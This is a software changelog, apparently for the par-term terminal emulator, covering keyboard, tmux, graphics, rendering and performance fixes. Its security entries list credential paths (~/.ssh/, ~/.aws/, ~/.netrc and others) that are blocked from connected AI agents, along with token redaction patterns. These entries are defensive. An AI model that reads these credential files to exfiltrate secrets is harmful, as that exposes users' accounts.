- **Drag-resizing split pane dividers only worked in one direction when mouse tracking was active.** The mouse motion reporting section intercepted move events before the divider-drag handler could process them. Dragging the divider toward the focused pane kept the mouse inside that pane's bounds, so motion reporting returned early and starved the drag handler. Added guards to skip motion reporting during active divider drags, and to prevent mouse tracking from consuming divider clicks in the press handler.
- **Hardcoded keyboard shortcuts used bare `Ctrl` instead of platform-native modifier on macOS.** Font size (Ctrl+Plus/Minus/0), clear scrollback (Ctrl+Shift+K), and clipboard history (Ctrl+Shift+H) all checked `ctrl` directly, so they fired on macOS even though the platform convention is Cmd. This caused user-configured `Cmd+Shift+Plus` bindings to be shadowed by the hardcoded Ctrl path. All three now use the platform-native modifier (Cmd on macOS, Ctrl on Linux/Windows) via `primary_modifier_with_shift` / platform `#[cfg]` helpers.
- **Ctrl+Underscore (and other Ctrl+punctuation) sent literal character instead of control code.** The input handler only mapped Ctrl+A-Z to control codes (ASCII 1-26). Ctrl with ASCII punctuation in the 0x40-0x5F range (`@`, `[`, `\`, `]`, `^`, `_`) now correctly maps to their control equivalents via `char & 0x1F`. Most notably Ctrl+_ (used by joe editor for undo) now sends 0x1F instead of literal underscore.
- **Kitty TGP virtual placement: image was rendered ~10% narrower than Sixel/iTerm2 at the same logical size.** `par-term-render::renderer::graphics::decode_placeholder_cell` deferred to the core's `diacritic_to_number`, which only mapped the first 64 of the 297 diacritics in the Kitty graphics-protocol spec; once a client emitted a placeholder cell with col index ≥ 64, the second-diacritic lookup returned `None`, the cell was rejected, and `scan_placeholder_cells`'s bounding-box scan stopped at column 63 — so a placement asked to fit in e.g. 75×26 cells rendered into only 64×26. Picked up `par-term-emu-core-rust` 0.42.1 which restores the full table, and updated `decode_placeholder_cell` and the `placeholder_cell` test helper to take `u16` row/col indices (the spec's 0..=296 range overflows `u8`); the third (MSB) diacritic is clamped to `u8::MAX` before being packed into the image-id byte. 0.42.1 also makes `CSI 16 t` return the renderer's actual cell pitch instead of a hardcoded 10×20.
- **Kitty TGP virtual placement images overflowed their cell extent.** With `preserve_aspect_ratio` on (the default), `GraphicsRenderer::render_graphics` and its per-pane sibling sized the on-screen rect by `tex_info.width × tex_info.height` (the texture's native pixels). For sixel/iterm2/regular kitty placements that's correct because the texture *is* the on-screen image. For virtual placements the texture is the originally-transmitted image at its source pixel size, while the on-screen footprint is dictated by the placement's cell extent (`c × r` in the `a=p` command — recorded in `width_cells`/`height_cells` after the cell-grid scan). When the two differed, the image bled past the placement boundary and overlapped subsequent terminal output. Branch on the virtual-placement high-bit id flag and use the cell-extent path for those, keeping native-pixel sizing for everything else.
- **Kitty TGP virtual placements never displayed (and aborted the per-frame render).** `TerminalManager::get_virtual_placements` returned the placement records as stored, but those records carry `pixels: vec![]` and `width`/`height` set to *cell counts* rather than pixel dimensions (see `KittyParser::build_graphic` line 530, "Virtual placements don't need pixel data"). The renderer then passed those zero-length pixel buffers + cell-count "dimensions" to `get_or_create_texture`, which validated `0 != cells × cells × 4` and returned `Err(InvalidTextureData)` on every frame. The `?` propagated up `render_pane_sixel_graphics`, aborting the whole pane's render pass for as long as a placement existed. Fix: merge each placement with its actual transmitted RGBA bytes (via `GraphicsStore::get_kitty_image`) before returning. Placements whose image hasn't been transmitted yet are skipped.
- **Kitty TGP virtual placements re-uploaded the GPU texture every frame.** `GraphicsRenderer::get_or_create_texture` blindly called `queue.write_texture` on every cache hit ("for animations") — for a 400×400 RGBA placement that's ~640 KB × 60 fps = 38 MB/s of GPU writes for a single static image. The GPU command queue saturated and the pane displaying the placement froze (other panes were unaffected because they had no virtual placements). Skip the re-upload when the cache id has the virtual-placement high-bit flag set; placements are static, not animated.
- Shift+Enter under tmux intermittently sending raw LF instead of CSI-u in release/LTO builds. The keyboard input path read terminal mode flags (`modify_other_keys_mode`, `application_cursor`, `is_alt_screen_active`) and the `tmux*` child-process detection via `tab.terminal.try_read()`, falling back to `(0, false, false)` on contention. With LTO/`opt-level=3` the renderer's per-frame `try_write` collided often enough that Shift+Enter was encoded as bare `\n`, which tmux re-encoded as Ctrl+J → `\x1b[106;5u` and Claude Code never saw a Shift+Enter. `Tab` now caches the last successfully-read mode flags and `shell_has_tmux_child` result in atomics, and the input handler reads those on contention instead of resetting to defaults.

### Changed
- Bumped `par-term-emu-core-rust` to 0.42.1 (removes local `patch.crates-io` override now that the Kitty TGP ingestion + query-response work is published to crates.io).
- Bumped `tokio` to 1.52, `notify-rust` to 4.17, `muda` to 0.19, `libc` to 0.2.186.

---

## [0.31.0] - 2026-05-01

### Security
- Self-update Gatekeeper verification — verifies code signatures and notarization before removing quarantine attributes on macOS app bundles
- Shader installer URL validation — enforces HTTPS-only with GitHub host allowlist
- Zip slip containment — verifies extracted paths remain within target directory
- Command allowlist for triggers — optional `allowed_commands` allowlist mode for trigger execution
- ACP agent shell fallback warning — logs warning when falling back to shell execution mode
- macOS FFI null-pointer safety — explicit null checks on `dlsym()` results in `macos_blur.rs`
- MCP trust boundary documentation — MCP stdin/stdout IPC documented as trust boundary
- Session logger i18n password redaction — covers 27 non-English prompt patterns
- Test fixture cleanup — replaced secret placeholders to eliminate secret scanner false positives

### Architecture
- ArcSwap\<Config\> migration — eliminates per-window config cloning on settings changes
- Config sub-struct extraction — `CursorConfig` and `MouseConfig` via `#[serde(flatten)]`
- Layer violation resolved — `par-term-config` no longer depends on `par-term-emu-core-rust`
- Config prelude modules — 10 domain prelude sub-modules with backward-compatible top-level imports
- Feature flags — `audio`, `mermaid`, `system-monitor`, and `mdns` with `#[cfg]`-gated call sites
- File extractions — split 5 oversized files into focused modules
- Test directory organization — 29 test files into 7 domain subdirectories
- Docs directory organization — 39 docs into `architecture/`, `features/`, `guides/` subdirectories
- GPU device loss recovery — `.expect()` calls replaced with error propagation and surface reconfiguration
- Event loop delay cap — 5-second `MAX_TOTAL_DELAY_MS` on snippet delays
- Render pipeline dedup — extracted `render_cells_to_target()` helper
- Cursor cell helper — extracted `emit_cursor_cell_bg()` from `build_pane_instance_buffers`

### Features
- Settings UI shader controls — grouped `// control` uniforms, safety badges, auto-dim readability, quick controls/keybindings for cycling, pausing, and toggling shaders. Profile overrides for shader settings.
- Assistant input history — per-session prompt history with Up/Down recall, persisted or session-only modes
- Assistant prompt library — Markdown-backed prompt library with YAML frontmatter, manageable from Settings and selectable from chat input
- Assistant extra agent roots — configurable extra roots including par-term shaders directory
- Assistant shader diagnostics tool — `shader_diagnostics` MCP tool for querying running shader state
- Assistant agent selector — Codex prioritized as first option
- Expanded custom shader controls — int sliders, select dropdowns, vec2, normalized point, range, log, angle, and channel selector control types
- Custom shader uniform controls — `// control` comments for float sliders, bool checkboxes, and color pickers with per-shader persistence
- Shader lint CLI and readability scoring — `par-term shader-lint` with `--readability`, `--apply`, and `--no-prompt` flags
- Terminal-aware shader uniforms — `iCommand`, `iFocusedPane`, `iScroll` uniforms for terminal-aware effects
- 18 new bundled shaders — 11 terminal-aware + 7 imports, total 73 (61 background + 12 cursor)
- Clear shader lint results button in Settings

### Removed
- Content Prettifier — removed `par-term-prettifier` crate and all related wiring

### Fixed
- Auto-dim under text now affects background shaders correctly without double-rendered text
- Codex Assistant shader edits work outside the repo root
- Assistant chat input grows up to 10 rows without hiding controls
- Custom shader cursor uniforms work correctly in alt-screen apps
- Assistant bottom controls placement corrected
- Bundled shader polish — `matrix_rain_2` and `pane_focus_regions` fixes
- Shader parameter edits no longer reset animation time
- Shader hot reload refreshes custom controls in Settings
- Global shader brightness slider now overrides metadata defaults
- Horizontal tab scrolling direction corrected
- Tab pills no longer shift when scroll buttons appear
- Tab pill shapes no longer clipped at non-integer DPI scales
- Mouse wheel scrolls tab list when hovering tab bar
- Tab clicks no longer fail or cause accidental text selection

---

## [0.30.12] - 2026-04-25

### Fixed
- **Unfocused split panes showed stale content** — two compounding bugs caused unfocused split panes to never update. (1) `Pane::start_refresh_task()` was defined but never called at split/restore entry points, so secondary panes had no polling task to detect output and trigger redraws. (2) The cell-cache fast path in `gather_pane_render_data` returned stale cached cells for unfocused panes because nothing refreshed their cache between frames. Fixed by starting per-pane refresh tasks at all split/restore entry points, gating the cache fast path to the focused pane only, and propagating `is_active` to pane refresh tasks on tab focus changes.

---

## [0.30.11] - 2026-04-24

### Fixed
- **Split panes: only the focused pane refreshed** — two compounding bugs caused unfocused split panes to show stale content. (1) `Pane::start_refresh_task()` was defined but never called, so secondary panes had no polling task to detect output changes and trigger redraws. (2) The cell-cache fast path in `gather_pane_render_data` skipped the generation check for unfocused panes, returning stale cached cells indefinitely. Fixed by starting per-pane refresh tasks at all split/restore entry points and gating the cache fast path to the focused pane only. Also propagates `is_active` to pane refresh tasks on tab focus changes so they poll at the correct rate.
- **Keyboard input stalls every 1–2 seconds in tmux** — async keyboard writes and refresh polling tasks used exclusive write locks (`write().await` / `try_write()`) on the outer `RwLock<TerminalManager>` when only shared read access was needed for `TerminalManager::write()` and `update_generation()`. This caused lock contention between the keyboard path and the refresh/render pipeline. All paths now use shared read locks (`read().await` / `try_read()`), allowing concurrent access. Investigation also revealed the primary stall source was tmux status-bar plugin scripts blocking tmux's single-threaded event loop (see tmux config recommendations).
- **Clicks in TUI apps (htop, lazygit, etc.) intermittently failed to register** — mouse event handling used exclusive write locks (`try_write`) on the outer `RwLock<TerminalManager>` when only shared read access was needed. This caused cascading lock contention: a previous async mouse-write task holding the write lock (blocked on the inner terminal mutex) prevented new clicks from acquiring the lock, silently dropping them. All mouse tracking queries and encoding paths now use shared read locks (`try_read`), allowing concurrent access and eliminating the contention chain.

### Performance
- **Frame timing and event-loop gap diagnostics** — added per-phase timing in the render pipeline (anim, layout, gather, GPU, post) and inter-frame gap detection in `about_to_wait`. These fire only when thresholds are exceeded (>16ms frame, >100ms gap) and help identify stalls without affecting normal performance.

---

## [0.30.10] - 2026-04-23

### Performance
- **Static tmux-heavy tabs could tank FPS even without par-term splits** — the pane-render path is used whenever the tab's pane manager exists, which includes the normal single-pane case. That path rebuilt and cloned pane cell buffers on every frame, so tabs with large static screen contents could render much slower than simpler tabs even when the PTY was idle. Pane cell snapshots are now cached across frames by terminal generation and scroll offset, with copy-on-write only when focused-pane decorations actually mutate the cells.
- **Animated frames walked every tab title on every render** — `update_animations()` refreshed all tab/pane titles every frame, touching terminal state for every open tab and making idle-tab count reduce FPS. Title refresh is now throttled instead of running at render cadence.

### Fixed
- **Geometric shape characters (◼ ◻ ■ □ ▪ ▫ ◾ ◽ ▬ ▮) rendered vertically squished** — the pane render path only handled box-drawing, half-blocks, and block elements (U+2580–U+259F); Geometric Shapes (U+25A0–U+25FF) fell through to the font path and landed on the glyph-snap branch, which preserved the font's short baseline-relative metrics. Filled variants now render as pixel-perfect rectangles via `get_geometric_shape_rect`, and outline variants go through the same center+scale-to-fill treatment previously applied to `Symbol` chars (ballot boxes, dingbats).

### Dependencies
- Bumped `notify-rust`, `muda`, `libc`, and `clap` to latest versions.
- Bumped `par-term-render` from 0.6.6 to 0.6.7.

---

## [0.30.9] - 2026-04-18

### Fixed
- **Ctrl+Alt+letter chords collapsed to plain Ctrl+letter without enhanced modifier reporting** — `Ctrl+Alt+P` and `Ctrl+P` both reached inner TUIs as `0x10` because Alt/Option was discarded before the C0 control byte was returned. par-term now preserves the Alt modifier using the configured Option-key mode; with the default `esc` mode, `Ctrl+Alt+P` emits `\x1b\x10`, which apps can distinguish from plain `Ctrl+P`.
- **Hardcoded primary-modifier handlers shadowed registered shortcuts with extra modifiers** — chords like `Ctrl+Alt+R` could incorrectly fire simpler `Ctrl+R` handlers because `primary_modifier()` matched even when additional modifiers were held. `primary_modifier()` and `primary_modifier_with_shift()` now require exclusive modifier sets; the duplicate hardcoded `CmdOrCtrl+R` command-history check has been removed.

---

## [0.30.8] - 2026-04-16

### Fixed
- **Shift+Enter still broken in kitty-keyboard TUIs under non-gateway tmux** — the previous fix relied on per-keypress `sysinfo` process-tree scanning to detect tmux, which was unreliable (failed silently, falling through to raw LF). tmux converts LF (0x0a) into Ctrl+J (its C0→Ctrl remapping in `tty-keys.c`), then re-encodes as `\x1b[106;5u` for `MODE_KEYS_EXTENDED_2` panes — the inner app never sees Shift+Enter. New approach: use alternate screen buffer state as the primary signal. TUI apps (and tmux wrapping TUIs) always enter alternate screen; when active, emit `\x1b[13;2u` so tmux's `extended-keys on` parser can re-encode for the pane's negotiated protocol. Process-tree detection kept as fallback. Shell context (no alternate screen) preserves the iTerm2 `\n` convention.
- **Unicode symbol characters (ballot boxes, dingbats) rendered vertically squished** — `BlockCharType::Symbol` characters (U+2600–U+26FF, U+2700–U+27BF) used baseline-relative font metrics that produce glyphs much shorter than the terminal cell height. Now centered in the cell and scaled to fill the cell height while maintaining aspect ratio.

---

## [0.30.7] - 2026-04-15

### Fixed
- **Shift+Enter lost as soft-newline in kitty-keyboard TUIs running under tmux** — apps like the pi agent detect `$TMUX` and negotiate the kitty-keyboard protocol with tmux, after which a raw `\n` is no longer interpreted as Shift+Enter (only `\x1b[13;2u` is). par-term was emitting LF in every scenario following the iTerm2 convention, so Shift+Enter silently no-op'd inside tmux. Two-part fix: (1) in gateway mode (`tmux -CC`), route Shift+Enter via `send-keys -t %N -H 0a` so the literal LF bypasses tmux's per-pane `modifyOtherKeys` re-encoding (the old `C-j` path was being rewritten to `\x1b[27;5;106~` for mode-2 apps); (2) in subprocess tmux, detect a `tmux*` process under the active tab's shell via sysinfo and emit `\x1b[13;2u` instead of `\n`, letting tmux's `extended-keys on` parser re-encode for whatever keyboard protocol the inner app has negotiated. Outside tmux the iTerm2 `\n` convention is preserved so Claude Code and other non-kitty TUIs keep working.

### Build
- **MSRV bumped from 1.91 to 1.94** across all workspace crates (matches latest stable Rust). CI and release workflows updated to use 1.94.1.

---

## [0.30.6] - 2026-04-11

### Fixed
- **Shift+digit/symbol sends unshifted char to crossterm apps outside tmux** — Claude Code and other crossterm-based TUIs received `1` instead of `!`, `[` instead of `{`, etc. when run in a normal tab (tmux masked the bug by re-encoding). par-term was emitting `modifyOtherKeys` sequences like `CSI 27;2;49~` for any Shift-modified printable, and crossterm cannot reverse-map a base codepoint to the shifted character without keyboard-layout tables. Fixed by matching iTerm2's `iTermModifyOtherKeysMapper` reference exactly: skip `modifyOtherKeys` encoding for any Shift-only combo (regardless of mode or character class) and let winit's layout-resolved shifted character pass through. Ctrl+digit and Ctrl+Shift+digit still encode via `modifyOtherKeys` as before.

---

## [0.30.5] - 2026-04-11

### Features
- **Move Tab to New Window** — tab context menu gains "Move Tab to New Window" and "Move Tab to Window ▸" (submenu listing every other par-term window). Moving a tab transfers its live PTY, scrollback, split panes, session logger, profile history, and custom title/color/icon without killing the shell. Tmux gateway and display tabs are disabled; solo-tab source windows auto-close after a merge into another window. A new keybinding action `MoveTabToNewWindow` pops the active tab out to a new window.

### Fixed
- **Tab click sometimes required a second click to switch** — when the FPS gate dropped a `RedrawRequested`, any events already sitting in `egui_winit`'s `raw_input` accumulator (tab click press+release) stalled until an unrelated wake, so the click appeared to be ignored. Added `pending_egui_repaint` tracking in `should_render_frame()` and extended the `about_to_wait` self-heal to re-arm a frame at the earliest eligible time so the gap closes on its own.

### Dependencies
- Bumped `par-term-emu-core-rust` from 0.41.0 to 0.41.1.

---

## [0.30.4] - 2026-04-03

### Fixed
- **Stale inline graphics persist after tmux split/clear** — when tmux redraws cells over Sixel/iTerm2/Kitty graphics without sending ED 2, images persisted indefinitely. Added three-layer invalidation: scroll detection, 500ms time-based grace period, and per-frame dirty-row threshold (>50% of graphic rows dirty).
- **Tab click leaks mouse press to tmux** — clicking a tab sometimes caused text selection/highlight in tmux panes. Fixed by always updating stored mouse position on cursor move, and marking tab-bar presses as consumed so the matching release is also blocked.
- **No UTF-8 locale when launched from Finder/Dock** — PTY environment had no LANG/LC_ALL/LC_CTYPE when launched outside a terminal, causing tmux and starship to fall back to ASCII. Now inherits locale vars from parent and defaults LANG to `en_US.UTF-8` when none are set.
- **Modifier keys stop working sporadically in alt-screen apps** — key handler used `try_write()` for read-only terminal mode queries; under render-thread write-lock contention, this failed and fell back to mode 0. Switched to `try_read()` for concurrent reader access.
- **Tmux box-drawing characters render as ASCII** — `build_shell_env()` did not inherit LANG/LC_ALL/LC_CTYPE from the parent process, so tmux fell back to ACS line-drawing. Fixed by inheriting locale env vars before merging user config overrides.

### Performance
- **FPS degradation in long tmux sessions** — two causes: (1) per-frame full cell Vec clone even on cache-hit frames, and (2) O(n) mark/history iteration growing linearly with session time. Fixed by restoring cache-hit guard and only iterating new entries beyond last synced position.

---

## [0.30.3] - 2026-04-01

### Fixed
- **Modifier keys ignored for special keys outside tmux** — Shift/Ctrl/Alt+Arrow, Home, End, PageUp/Down, Insert, Delete, and F1-F12 sent unmodified escape sequences. Alt-screen apps (vim, htop) could not distinguish modified from plain keys. Now emits xterm-standard modifier-parameterized sequences.
- **URL underline position wrong in split panes and with scrollbar** — URL detection used renderer grid dimensions instead of actual pane terminal dimensions, causing row misalignment and underlines at wrong positions. Fixed by capturing terminal grid dims in the cell snapshot.
- **URL underline drifts when scrolling** — on lock-contention frames, stale URLs used old scroll offset while the renderer used the new one. Fixed by storing and using the detection-time scroll offset consistently.
- **URL underline lags behind content in alt-screen editors** — pane could acquire fresher cells than URL detection saw. Fixed by always populating pane cell cache from `extract_tab_cells`.
- **Content wraps incorrectly on split pane focus change** — clicking a pane with a scrollbar caused one frame of wrong text wrapping. Fixed by invalidating cached cells when dimensions don't match after scrollbar-induced resize.
- **Scrollbar disappears when split pane loses focus** — scrollbar inset was only applied to the focused pane, causing layout reflow on click. Fixed: scrollbar inset now applies to all panes in split mode; scrollbar shows for any pane with scrollback.
- **Per-pane scrollbar positioning wrong on HiDPI** — double-counted global insets already baked into viewport bounds. Fixed by deriving insets purely from viewport bounds.
- **Scrollbar width not rescaled on DPI change** — moving window between displays left scrollbar at old DPI width. Fixed by rescaling in `set_scale_factor`.

### Performance
- **Eliminate blocking lock in URL detection** — reuse cells from `extract_tab_cells` instead of re-acquiring `pty_session.lock()` + `terminal.lock()`. Eliminates FPS drops (60→12) with tmux 6+ panes. OSC 8 hyperlinks now fetched via non-blocking `try_get_all_hyperlinks()`.

---

## [0.30.2] - 2026-03-29

### Performance
- **Eliminate blocking mutex contention in render loop** — replaced blocking `lock()` calls in `get_cells_with_scrollback()` with non-blocking `try_lock()` and cache fallback. Fixes severe FPS drops (60→5) with animated shaders when tmux has many active panes.
- **Skip redundant cell generation for focused pane** — focused pane cells are now cached after the first call per frame, eliminating a duplicate cell generation + lock acquisition.
- **Upload only used portion of pane instance buffers** — GPU buffer uploads now send only the populated `[..index]` slice instead of the full window-grid-sized array, reducing per-pane staging bandwidth.

---

## [0.30.1] - 2026-03-26

### Fixed
- **macOS/Linux: Shift+letter broken inside apps using modifyOtherKeys mode 2** — applications built with crossterm (e.g. Claude Code) set modifyOtherKeys mode 2, which caused par-term to encode `Shift+a` as `CSI 27;2;97~`. Crossterm receives this as `KeyEvent { code: Char('a'), modifiers: SHIFT }` but does not apply the SHIFT modifier to uppercase the character, producing lowercase `a`. Fix: shift-only alphabetic key combinations are now exempted from mode-2 encoding (matching the existing mode-1 exemption), allowing the logical-key path to send `'A'` directly.
- **Text selection highlight does not follow content when scrolling** — selection coordinates were stored as viewport-relative rows with no record of the scroll offset at capture time. After scrolling, `is_cell_selected` still tested the original viewport rows, freezing the highlight at those visual positions while the selected content moved. Fix: `Selection` now records `scroll_offset` at capture time; the renderer adjusts rows by the delta between the stored and current offsets before highlighting. Applies to all selection modes (normal, line, rectangular) in both single-pane and split-pane layouts.

---

## [0.30.0] - 2026-03-26

### Fixed
- **Windows: Shift/Ctrl/Alt stop working after a notification or popup briefly steals focus** — on Windows, `WM_NCACTIVATE(false)` fires when any notification balloon or popup window becomes active, causing winit to emit `ModifiersChanged(empty)` and zero out all modifier state. Because keyboard focus is never actually lost, no `WM_SETFOCUS` fires to restore the state, leaving Shift/Ctrl/Alt permanently broken until the key is re-pressed. Fix: `InputHandler` now synthesizes modifier-state updates directly from `KeyboardInput` events for physical modifier keys (ShiftLeft/Right, ControlLeft/Right, AltLeft/Right, SuperLeft/Right). This is a no-op in the normal path (winit guarantees `ModifiersChanged` fires before `KeyboardInput`) and only corrects state when `ModifiersChanged` delivery is stale or missing.
- **tmux text selection: highlight persists and clipboard not populated on release** — when clicking between tmux panes, trackpad tap jitter could cause a press→drag→release sequence to be forwarded to tmux (which interpreted it as an empty selection), while simultaneously starting a local selection that was never finished. Root cause: `try_send_mouse_event` uses `try_write()` which can miss the lock during press (PTY reader holds it), causing the press to be handled locally (starting a selection); the release then succeeds via the alt-screen path and is consumed by tracking without completing the local selection. Fix: after tracking consumes a release, check for a pending local selection and call `handle_left_mouse_release()` to copy the text and clear the highlight.

### Security
- **ACP sensitive-path blocklist extended** — `is_sensitive_path()` now blocks `~/.aws/`, `~/.docker/`, `~/.netrc`, `~/.config/gh/`, and `~/.config/gcloud/` in addition to the existing `~/.ssh/`, `~/.gnupg/`, `/etc/` entries, closing a credential-exfiltration vector for connected AI agents with `auto_approve` enabled.
- **`NotebookEdit` reclassified as write operation** — previously listed as a read-only tool in the ACP permission auto-approval logic, allowing agents to silently modify Jupyter notebooks. Now routes through the write-path escalation and requires user approval.
- **ACP agent TOML override warning** — when a user-config-dir agent TOML overrides a built-in embedded agent identity, a warning is now logged and displayed, making the substitution visible.
- **Session logger credential redaction expanded** — added patterns for `GITHUB_TOKEN=`, `HEROKU_API_KEY=`, `npm_token=`, `pypi_token=`, `gitlab_token=`, `circleci_token=`, and `Bearer <token>`. Plain-text log files now include a header warning documenting known redaction limitations.
- **`resolve_shell_path()` validates `$SHELL` against allowlist** — the function now checks the shell basename against a known-shells allowlist before use, falling back to `/bin/sh` with a warning for unknown values.
- **`make clean` removes project-root log files** — `*.log` files at the repo root are now deleted by the `clean` target.

### Architecture
- **Resolved `render_pipeline` `#[path]` module redirect** — `render_pipeline` was declared via `#[path = "../render_pipeline/mod.rs"]` inside `window_state`, making it a logical child while physically a sibling. It is now declared directly in `src/app/mod.rs`, fixing silent `super::` path resolution and unblocking future `WindowState` decomposition.
- **`FontRenderingConfig` extracted from `Config`** — `font_antialias`, `font_hinting`, `font_thin_strokes`, and `minimum_contrast` are now grouped under `#[serde(flatten)] pub font_rendering: FontRenderingConfig`. Fully backward compatible with existing YAML configs.
- **`WindowConfig` extracted from `Config`** — `window_opacity`, `window_always_on_top`, `window_decorations`, `blur_enabled`, `blur_radius`, `window_padding`, `hide_window_padding_on_split`, and `snap_window_to_grid` now live under `#[serde(flatten)] pub window: WindowConfig`. Fully backward compatible with existing YAML configs.
- **Glyph font-fallback loop deduplicated** — `resolve_glyph_with_fallback()` extracted as a shared `CellRenderer` method; `text_instance_builder.rs` and `pane_render/mod.rs` both call it, eliminating the duplicated ~60-line font-fallback loop.
- **`pane_render/mod.rs` reduced below 800-line target** — powerline fringe logic extracted to `powerline.rs` (116 lines) and block-character rendering extracted to `block_char_render.rs` (222 lines). File reduced from 1,062 → 792 lines.

### Code Quality
- **`check_trigger_actions` refactored** — the 630-line God method now delegates to focused private helpers: `dispatch_trigger_action`, `handle_run_command_action`, `handle_send_text_action`, `handle_split_pane_action`, `handle_mark_line_action`.
- **Cursor-contrast logic deduplicated** — `compute_cursor_text_color()` extracted as a shared `pub(crate)` free function in `instance_buffers.rs`; both render paths now call it.
- **`show_action_edit_form` decomposed** — per-action-type form rendering extracted into eight private helper functions (~60 lines each), replacing a single 413-line inline match block.
- **`Vec<char>` hot-path allocation eliminated** — per-cell `grapheme.chars().collect::<Vec<char>>()` in the render loop replaced with direct iterator calls (`chars().next()`, `chars().nth(1)`).
- **`RowCacheEntry` phantom struct replaced** — `pub(crate) struct RowCacheEntry {}` replaced with `pub(crate) type RowCacheEntry = bool`.
- **`ActionBase` helper added to `CustomActionConfig`** — `base()` / `apply_base()` methods reduce `set_keybinding`, `set_prefix_char`, `set_keybinding_enabled` from 18-line match blocks to 4-line calls; `into_copy()` reduced from ~70 lines to 10.
- **Repeat action bounded** — `MAX_SAFE_REPEAT_COUNT = 100` guard added in `snippet_actions.rs` to prevent config-based DoS from unbounded `thread::sleep` loops.
- **Orphaned `test_cr.rs` and `test_grid.rs` deleted** — standalone files at repo root that were not part of any crate.

### Documentation
- **`CONTRIBUTING.md` factual corrections** — fixed stale module paths (`src/terminal/` → `par-term-terminal/src/`), wrong sub-crate count (13 → 14, added `par-term-prettifier` to Layer 2 table), wrong `input_events` path (file → directory), wrong incremental build time (30–40s → 1–2s), and wrong `dev-release` profile specs (opt-level 3 / thin LTO → opt-level 2 / no LTO).
- **README config default corrected** — `tab_bar_mode` example corrected from `when_multiple` to `always` (the actual default since v0.20.0).
- **`docs/MIGRATION.md` created** — documents breaking behavior changes across v0.20.0, v0.25.0, and v0.27.0 including renamed config fields, security-gated trigger execution, and prettifier external-commands default-deny.
- **`docs/README.md` navigation improvements** — added `Contributing` link to Architecture & Development table; added `Getting Started` as first row in the Getting Started table.
- **README CI badge added** — GitHub Actions CI status badge now shown in the badge row.
- **`docs/DOCUMENTATION_STYLE_GUIDE.md` updated** — added explicit "Actual Layout: Flat docs/ Directory" section documenting the conscious deviation from the prescribed subdirectory structure.

---

## [0.29.2] - 2026-03-25

### Fixed
- **Clicking a tab while the app is unfocused now reliably selects that tab** — focus-clicks on the tab bar were forwarded to egui, but egui's `clicked_by()` detection could miss them if pointer state was stale from when the window lost focus. The native event handler now also hit-tests the cached tab rects directly and stores a pending switch that fires in post-render if egui doesn't detect the click itself.
- **Cmd+Shift+/- characters no longer leak to the terminal** — font size increase/decrease shortcuts now also handle the shifted variants (`Cmd+Shift+=` producing `+`, `Cmd+Shift+-` producing `_`) so the characters are consumed instead of being forwarded to the PTY.
- **Ctrl+L and Ctrl+Shift+K now target the focused pane in split-pane mode** — clear screen and clear scrollback were always operating on the tab's root terminal; they now route through the focused pane's terminal, matching normal keyboard input routing.
- **`--shader` CLI flag now overrides configured shader and background image** — `create_window()` was reloading config from disk after `App::new()` patched it with the CLI shader, silently discarding the override. The patch is now re-applied after each config reload so `--shader <name>` and `--screenshot` work correctly for gallery generation.

### Changed
- **Gallery screenshots added for `jellyfish.glsl` and `rain-glass.glsl`** — two background shaders were missing from `gh-pages/gallery/`.
- **Shader manifest regenerated** — `shaders/manifest.json` updated to include SHA256 hashes for all 75 shader bundle files.
- **Documentation sync** — corrected stale values across multiple docs: `blur_radius` default (`20` → `8` in WINDOW_MANAGEMENT.md), `tab_html_titles` default (`true` → `false` in TABS.md), settings section label in ACCESSIBILITY.md, badge display values in PRETTIFIER.md, shader debug file paths in TROUBLESHOOTING.md, and missing child-process environment variables in ENVIRONMENT_VARIABLES.md. README shader count updated to 52+.

---

## [0.29.1] - 2026-03-20

### Fixed
- **URL hover cursor no longer gets stuck as a pointer** — moving the mouse from a URL link into the tab bar or opening the profile drawer now correctly restores the cursor and title when leaving a URL.
- **Paste routes to the focused pane in native split panes** — keyboard and middle-click paste now targets the focused pane's PTY instead of always using the primary pane.
- **URL detection underlines no longer persist or appear at wrong positions in split panes** — the cache-miss check now uses the focused pane's terminal generation, so content changes correctly trigger URL re-detection.
- **Middle-click paste now focuses the clicked pane in split panes** — middle-clicking a non-focused pane now switches keyboard focus before dispatching the paste.
- **Clicking a tab while the app is in the background now selects that tab (macOS)** — `acceptsFirstMouse` is now enabled so the activation click is forwarded to the app.
- **Updated dependencies** — bumped `clap`, `objc2`, `rodio`, and `tar` to latest versions.

---

## [0.29.0] - 2026-03-17

### Added
- **Per-pane title tracking** — each pane now stores its own last-known title (`title` + `has_default_title` fields on `Pane`). `Tab::update_title()` iterates all panes each frame and updates each pane's title from its own terminal's OSC sequences and shell-integration CWD, then derives the tab bar title from the focused pane. Switching focus between split panes now instantly reflects the correct title without waiting for the next terminal output. Local hostname and home-directory lookups are hoisted once per frame (not once per pane) to avoid redundant syscalls in split-pane configurations.
- **Hide tmux control-mode gateway tab** — new config option `tmux_hide_gateway_tab` hides the `tmux -CC` gateway tab from the tab bar while tmux window tabs are active. The gateway tab is automatically restored when the session ends. Configurable in **Settings → Advanced → Tmux**.
- **Tmux session persistence across restarts** — the active tmux control-mode session name is now saved and restored with window session state, automatically reconnecting to the tmux session on app restart.

### Fixed
- **Stale mouse state when switching pane focus** — clicking to switch focus between split panes could leave `button_pressed = true` on the old pane, causing spurious text selection on the next click back. The old pane's mouse state is now explicitly cleared during focus transfer.
- **Tmux control-mode crash on key press** — fixed a panic when pressing keys in tmux control mode before the session was fully initialized.
- **Tmux control-mode display-tab, TUI content, and mouse routing** — fixed several tmux control-mode issues: display-tab close handling, TUI content rendering in tmux panes, and mouse event routing to the correct tmux pane.

---

## [0.28.0] - 2026-03-14

### Added
- **Duplicate Tab keybinding** — `duplicate_tab` is now a named keybinding action, allowing users to assign any hotkey to clone the current tab via **Settings → Keyboard → Actions**. The action was previously only accessible via the tab context menu and macOS menu bar.
- **New tab position** — new config option `new_tab_position` controls where new tabs are inserted in the tab bar. `end` (default) preserves existing behavior; `after_active` inserts the new tab immediately to the right of the currently active tab. Applies consistently to all user-initiated new-tab actions (keyboard shortcut, "+" button, profile picker, custom `NewTab` actions). Session undo and arrangement restore are unaffected — they always restore tabs to their original positions. Configurable in **Settings → Window → Tab Bar**; searchable via "new tab position" / "after active".
- **Per-tab tmux auto-connect via profiles and arrangements** — profiles can now automatically connect to a named tmux session when opened, and arrangements capture/restore that session on save/restore:
  - **Profile fields** — `tmux_session_name` (string, empty = disabled) and `tmux_connection_mode` (`control_mode` / `normal`). Uses create-or-attach semantics (`tmux new-session -A -s <name>`), so the session is created if absent or reattached if it already exists.
  - **Control Mode** (default) — connects via `tmux -CC` for full par-term integration: pane sync, window tabs per tmux window, and input routing.
